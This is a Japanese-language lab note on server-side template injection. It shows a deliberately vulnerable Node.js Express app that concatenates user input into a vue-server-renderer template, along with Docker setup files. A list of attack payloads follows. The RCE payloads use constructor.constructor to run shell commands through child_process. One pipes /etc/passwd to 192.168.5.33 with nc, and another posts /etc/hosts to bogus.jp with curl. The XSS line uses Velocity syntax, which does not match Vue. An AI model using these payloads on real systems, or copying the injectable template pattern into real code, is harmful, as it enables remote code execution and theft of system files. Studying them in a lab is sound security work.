# サーバーサイドテンプレートインジェクション

## 脆弱なソースコード　（nodejs vue/vue-server-renderer)

```
//Same for all javascritp template tengines
const express = require('express')
var bodyParser = require('body-parser');
const app = express()
app.use(bodyParser.json());
app.use(bodyParser.urlencoded({ extended: true }));

//Dependent of Templating engine
const Vue = require('vue');
const renderer = require('vue-server-renderer').createRenderer()
const port = 5068
function getHTML(input){
    var pre_template =`<!DOCTYPE html><html><body>
    <form action="/" method="post">
        First name:<br>
    <input type="text" name="name" value="">
    <input type="submit" value="Submit">
    </form><p>Hello `+input+`</p></body></html>`

    var app = new Vue({template: pre_template })

    var html= "";
    renderer.renderToString(app, (err, result) => {
        if (err) throw err
        html = result;
        })
    console.log(input);
    return html;
}
app.post('/', (request, response) => {
    var input = request.param('name', "")
    var html = getHTML(input)
    response.send(html);
})
app.get('/', (request, response) => {
    var html = getHTML("")
    response.send(html)
})
app.listen(port, (err) => {
    if (err) {
        return console.log('something bad happened', err)
    }
    console.log(`server is listening on ${port}`)
})
```

- Dockerfile

```
FROM node:6
COPY src/ /home
RUN npm install
RUN /home/requirements.sh
```

- requirements.sh

```
npm install express@4.18.1
npm install vue@2.7.8
npm install vue-server-renderer@2.7.8
```


## 攻撃する方法

### XSS

`#set($xss = '<script>alert(1);</script>') $xss`

### RCE
`{{constructor.constructor("global.process.mainModule.require('child_process').execSync('sleep 5').toString()")()}}`

`{{constructor.constructor("global.process.mainModule.require('child_process').execSync('cat /etc/passwd | nc 192.168.5.33 7777').toString()")()}}`

`{{constructor.constructor("global.process.mainModule.require('child_process').execSync('curl -XPOST http://bogus.jp/postaccess.php -d @/etc/hosts').toString()")()}}`

## 参考

